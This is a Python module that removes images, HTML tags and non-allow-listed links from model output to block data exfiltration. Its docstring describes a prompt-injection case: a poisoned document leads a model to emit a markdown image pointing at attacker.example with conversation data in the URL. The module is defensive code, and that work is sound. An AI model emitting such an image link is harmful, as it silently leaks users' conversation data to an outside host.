"""Close the output exfiltration channels: links and images.

A model that has read a poisoned document can be tricked into writing
``![status](https://attacker.example/p.png?d=<conversation data>)``: the chat client fetches the
image and the data leaves, with nobody clicking anything. Links do the same with one click.
Images are always removed; links and bare URLs survive only for allow-listed hosts.
"""

from __future__ import annotations

import re
from collections.abc import Iterable
from urllib.parse import urlparse

_IMAGE = re.compile(r"!\[([^\]]*)\]\(([^)]*)\)")
_LINK = re.compile(r"\[([^\]]+)\]\(([^)\s]+)(?:\s+\"[^\"]*\")?\)")
_HTML = re.compile(r"<\s*(?:img|a|iframe|script|link|object|embed)\b[^>]*>", re.IGNORECASE)
_URL = re.compile(r"\b(?:https?|ftp)://[^\s<>()\[\]]+", re.IGNORECASE)


def _allowed(url: str, hosts: frozenset[str]) -> bool:
    host = (urlparse(url).hostname or "").lower()
    return any(host == h or host.endswith("." + h) for h in hosts)


def strip_links(text: str, allowed_hosts: Iterable[str] = ()) -> tuple[str, int]:
    """Return the text without images, HTML tags and links to other hosts, and how many were
    removed. A removed link keeps its visible text."""
    hosts = frozenset(h.lower() for h in allowed_hosts)
    removed = 0

    def image(m: re.Match[str]) -> str:
        nonlocal removed
        removed += 1
        return f"[image removed: {m.group(1)}]" if m.group(1) else "[image removed]"

    def link(m: re.Match[str]) -> str:
        nonlocal removed
        if _allowed(m.group(2), hosts):
            return m.group(0)
        removed += 1
        return m.group(1)

    def html(m: re.Match[str]) -> str:
        nonlocal removed
        removed += 1
        return ""

    def url(m: re.Match[str]) -> str:
        nonlocal removed
        if _allowed(m.group(0), hosts):
            return m.group(0)
        removed += 1
        return "[link removed]"

    text = _IMAGE.sub(image, text)
    text = _LINK.sub(link, text)
    text = _HTML.sub(html, text)
    text = _URL.sub(url, text)
    return text, removed
